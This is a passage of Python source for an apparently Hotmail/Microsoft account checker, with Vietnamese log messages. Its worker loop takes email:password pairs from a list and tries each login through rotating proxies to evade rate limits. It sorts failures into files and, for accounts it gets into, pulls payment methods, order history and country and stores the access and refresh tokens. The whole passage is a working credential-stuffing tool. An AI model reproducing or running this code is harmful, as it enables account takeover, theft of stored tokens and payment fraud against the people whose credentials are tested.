                "scope": requested_scope,
            },
            headers=token_headers,
            timeout=timeout,
            allow_redirects=False,
        )
        token_text = token_resp.text
        if token_resp.status_code != 200:
            return LOGIN_NOT_ACCESS_TOKEN, f"Token endpoint returned {token_resp.status_code}: {_trim_for_error(token_text)}", None

        token_json = token_resp.json()
        if token_json.get("error"):
            return LOGIN_NOT_ACCESS_TOKEN, f"{token_json.get('error')}: {token_json.get('error_description')}", None

        access_token = token_json.get("access_token")
        refresh_token = token_json.get("refresh_token")
        returned_scope = _normalize_scope(token_json.get("scope") or requested_scope)
        if not access_token:
            return LOGIN_NOT_ACCESS_TOKEN, "Token response did not include access_token.", None
        if not refresh_token:
            return LOGIN_NOT_ACCESS_TOKEN, "Token response did not include refresh_token.", None
        if not _has_required_scopes(returned_scope, requested_scope):
            return LOGIN_NOT_ACCESS_TOKEN, f"Token scope mismatch: {returned_scope}", None
        return LOGIN_SUCCESS, "Token acquired.", token_json
    except requests.Timeout:
        return LOGIN_ERROR, "Token acquisition timed out.", None
    except requests.RequestException as exc:
        return LOGIN_ERROR, str(exc), None
    except Exception as exc:
        return LOGIN_ERROR, str(exc), None


def worker_main(
    worker_id,
    file_lock,
    stop_event,
    accounts_queue,
    runtime_config,
    log_queue=None,
    worker_stop_event=None,
    current_map=None,
):
    current_data = None

    def _set_current(data: str | None):
        nonlocal current_data
        current_data = str(data or "").strip() or None
        if current_map is None:
            return
        try:
            if current_data:
                current_map[int(worker_id)] = current_data
            else:
                current_map.pop(int(worker_id), None)
        except Exception:
            pass

    def _clear_current():
        _set_current(None)

    def _save_current_to_stop():
        target = str(current_data or "").strip()
        if not target:
            return 0
        try:
            return append_unique_lines(runtime_config.output.stop_file, [target], file_lock, log_queue)
        except Exception as exc:
            worker_log(log_queue, worker_id, f"Khong ghi duoc stop.txt: {exc}", level="WARN")
            return 0

    try:
        while True:
            timeout_seconds = runtime_config.timeout_seconds
            rest_seconds = runtime_config.worker_rest_seconds
            use_proxy = runtime_config.use_proxy

            if stop_event.is_set():
                break
            if worker_stop_event is not None and worker_stop_event.is_set():
                break

            try:
                data = accounts_queue.get(timeout=0.5)
            except queue.Empty:
                if worker_stop_event is not None and worker_stop_event.is_set():
                    break
                continue
            except Exception:
                break

            if data is None:
                worker_log(log_queue, worker_id, "HET DATA", level="INFO")
                break

            _set_current(data)
            try:
                _remove_account_from_source(runtime_config.accounts_file, current_data, file_lock, log_queue, worker_id)
            except Exception:
                pass

            timeout_seconds, rest_seconds, use_proxy = _load_live_runtime_values(runtime_config)

            clean_line = str(data or "").strip()
            # Ho tro linh hoat ca dinh dang email|password va email:password
            if "|" in clean_line:
                parts = [p.strip() for p in clean_line.split("|") if p.strip()]
            elif ":" in clean_line:
                parts = [p.strip() for p in clean_line.split(":") if p.strip()]
            else:
                parts = []

            if len(parts) < 2:
                worker_log(log_queue, worker_id, f"Format sai: {data}", level="WARN")
                save_data(
                    _format_output_entry(data, "InvalidFormat", f"Format sai: {data}"),
                    file_lock,
                    runtime_config.output.data_rac,
                    log_queue,
                )
                _clear_current()
                continue

            email = parts[0]
            password = parts[1]

            if not is_email_format_valid(email):
                worker_log(log_queue, worker_id, f"Email khong hop le: {email}", level="WARN")
                save_data(
                    _format_output_entry(data, "InvalidEmail", f"Email khong hop le: {email}"),
                    file_lock,
                    runtime_config.output.data_rac,
                    log_queue,
                )
                _clear_current()
                continue

            if not stop_event.is_set():
                time.sleep(random.uniform(0.05, 0.25))

            proxy_client = _get_shared_proxy_client() if use_proxy else None
            lease_holder = [None]
            if use_proxy and proxy_client is not None:
                lease_holder[0] = proxy_client.lease_direct_proxy()
                if lease_holder[0] is not None:
                    proxy = lease_holder[0]["proxy_url"]
                else:
                    # Neu cum docker_proxy chua co proxy song -> doi nhip ngan va thu xin lai 1 vong nua
                    time.sleep(1.5)
                    lease_holder[0] = proxy_client.lease_direct_proxy()
                    proxy = lease_holder[0]["proxy_url"] if lease_holder[0] else _pick_random_proxy(runtime_config, use_proxy=True)
            else:
                proxy = _pick_random_proxy(runtime_config, use_proxy=use_proxy)

            if use_proxy and proxy is None:
                worker_log(log_queue, worker_id, "Khong co proxy nao con song sau khi kiem tra, tam hoan tai khoan nay tranh Error.", level="WARN")
                save_data(
                    _format_output_entry(data, "NoLiveProxy", "Khong co proxy con song"),
                    file_lock,
                    runtime_config.output.stop_file,
                    log_queue,
                )
                _clear_current()
                continue

            worker_log(log_queue, worker_id, f"DATA = {data} | PROXY = {_mask_proxy_for_log(proxy)}", level="INFO")

            try:
                session, login_status, login_message, tokens, used_proxy = authenticate_with_retry(
                    email,
                    password,
                    runtime_config,
                    timeout_seconds,
                    use_proxy=use_proxy,
                    preferred_proxy=proxy,
                    max_attempts=None,
                    proxy_client=proxy_client,
                    lease_holder=lease_holder,
                )
                if used_proxy and used_proxy != proxy:
                    worker_log(log_queue, worker_id, f"Retry login voi proxy khac: {_mask_proxy_for_log(used_proxy)}", level="INFO")
                try:
                    if login_status == LOGIN_NOT_EXIST:
                        worker_log(log_queue, worker_id, "Tai khoan khong ton tai.", level="WARN")
                        save_data(
                            _format_output_entry(data, login_status, login_message or "Tai khoan khong ton tai."),
                            file_lock,
                            runtime_config.output.not_exist,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status == LOGIN_WRONG_PASS:
                        worker_log(log_queue, worker_id, "Sai mat khau", level="WARN")
                        save_data(
                            _format_output_entry(data, login_status, login_message or "Sai mat khau"),
                            file_lock,
                            runtime_config.output.wrong_pass,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status == LOGIN_TOO_MANY:
                        worker_log(
                            log_queue,
                            worker_id,
                            format_login_status_message(login_status, login_message, localized=True),
                            level="WARN",
                        )
                        save_data(
                            _format_output_entry(
                                data,
                                login_status,
                                format_login_status_message(login_status, login_message),
                            ),
                            file_lock,
                            runtime_config.output.too_many_requests,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status == LOGIN_HELP_US:
                        worker_log(log_queue, worker_id, "Yeu cau xac minh them", level="WARN")
                        save_data(
                            _format_output_entry(data, login_status, login_message or "Yeu cau xac minh them"),
                            file_lock,
                            runtime_config.output.help_us,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status == LOGIN_ACCOUNT_LOCKED:
                        worker_log(log_queue, worker_id, "Tai khoan da khoa", level="WARN")
                        save_data(
                            _format_output_entry(data, login_status, login_message or "Tai khoan da khoa"),
                            file_lock,
                            runtime_config.output.account_locked,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status == LOGIN_NOT_ACCESS_TOKEN:
                        worker_log(log_queue, worker_id, f"Khong lay duoc token: {login_message}", level="WARN")
                        save_data(
                            _format_output_entry(data, login_status, login_message or "Khong lay duoc token"),
                            file_lock,
                            runtime_config.output.not_access_token,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if login_status != LOGIN_SUCCESS or not tokens:
                        worker_log(log_queue, worker_id, f"Loi trong qua trinh dang nhap: {login_message}", level="ERROR")
                        save_data(
                            _format_output_entry(data, login_status or LOGIN_ERROR, login_message or "Loi trong qua trinh dang nhap"),
                            file_lock,
                            runtime_config.output.error_file,
                            log_queue,
                        )
                        _clear_current()
                        continue
                    if session is None:
                        raise RuntimeError(login_message or "Khong tao duoc session dang nhap")

                    access_token = tokens.get("access_token")
                    refresh_token = tokens.get("refresh_token")
                    if not (access_token and refresh_token):
                        worker_log(log_queue, worker_id, "Khong lay duoc access_token", level="WARN")
                        save_data(
                            _format_output_entry(data, LOGIN_NOT_ACCESS_TOKEN, "Khong lay duoc access_token"),
                            file_lock,
                            runtime_config.output.not_access_token,
                            log_queue,
                        )
                        _clear_current()
                        continue

                    try:
                        session_ua = getattr(session, "_hotmail_ua", USER_AGENT)
                        payment_info, payment_err = get_payment_methods(
                            session,
                            session_ua,
                            timeout_seconds,
                        )
                        if payment_info:
                            payment_info_text = payment_info
                        else:
                            payment_info_text = "Payment Methods = [] | RESULT_STATUS: FETCH_ERROR"
                        if payment_err:
                            worker_log(
                                log_queue,
                                worker_id,
                                f"Khong lay duoc payment: {payment_err}",
                                level="WARN",
                            )

                        orders_text, order_market, orders_err = get_order_history(
                            session,
                            session_ua,
                            timeout_seconds,
                        )
                        if orders_err:
                            worker_log(
                                log_queue,
                                worker_id,
                                f"Khong lay duoc order history: {orders_err}",
                                level="WARN",
                            )

                        country = resolve_account_country(
                            email=email,
                            access_token=access_token,
                            payment_info=payment_info,
                            timeout_seconds=min(5, int(timeout_seconds or 5)),
                            session=session,
                        )
                        if (not country or country == "UNKNOWN") and order_market:
                            country = order_market
                        country_text = f"Country: {country}" if country else "Country: UNKNOWN"

                        line = f"{data} | {country_text} | {payment_info_text} | {orders_text}"
                        save_data(line, file_lock, runtime_config.output.ok_file, log_queue)
                        # Ghi tokens.jsonl sau khi da lay xong Country + Payment + Orders de giu nguyen day du thong tin
                        upsert_token_jsonl(
                            file_path=runtime_config.output.tokens_file,
                            account=line,
                            access_token=access_token,
                            refresh_token=refresh_token,
                            client_id=runtime_config.client_id,
                            file_lock=file_lock,
                        )

                    except Exception as exc:
                        if stop_event.is_set():
                            raise KeyboardInterrupt()
                        worker_log(log_queue, worker_id, f"Loi khi lay du lieu payment: {exc}", level="ERROR")
                        save_data(
                            _format_output_entry(data, LOGIN_ERROR, f"Loi khi lay du lieu payment: {exc}"),
                            file_lock,
                            runtime_config.output.error_file,
                            log_queue,
                        )
                        _clear_current()
                        continue
                finally:
                    try:
                        if session is not None:
                            session.close()
                    except Exception:
                        pass
                    if proxy_client is not None and lease_holder[0] is not None:
                        proxy_client.release_direct_lease(lease_holder[0], rotate=True)
                        lease_holder[0] = None
                    elif use_proxy and not stop_event.is_set() and (used_proxy or proxy):
                        _rotate_local_proxy_ip(used_proxy or proxy)

                _clear_current()

            except KeyboardInterrupt:
                worker_log(log_queue, worker_id, "Nhan lenh STOP", level="INFO")

            except Exception as exc:
                if stop_event.is_set():
                    worker_log(log_queue, worker_id, "Dung trong luc dang xu ly account, dua vao stop.txt", level="INFO")
                else:
                    worker_log(log_queue, worker_id, f"Loi: {exc}", level="ERROR")
                    save_data(
                        _format_output_entry(data, LOGIN_ERROR, str(exc)),
                        file_lock,
                        runtime_config.output.error_file,
                        log_queue,
                    )
                    _clear_current()

            finally:
                if stop_event.is_set() and current_data:
                    _save_current_to_stop()
                    _clear_current()
                try:
                    run_or_stop(stop_event, sleep_seconds, rest_seconds, stop_event)
                except Exception:
                    pass

    except KeyboardInterrupt:
        worker_log(log_queue, worker_id, "Thoat", level="INFO")
    finally:
        _clear_current()
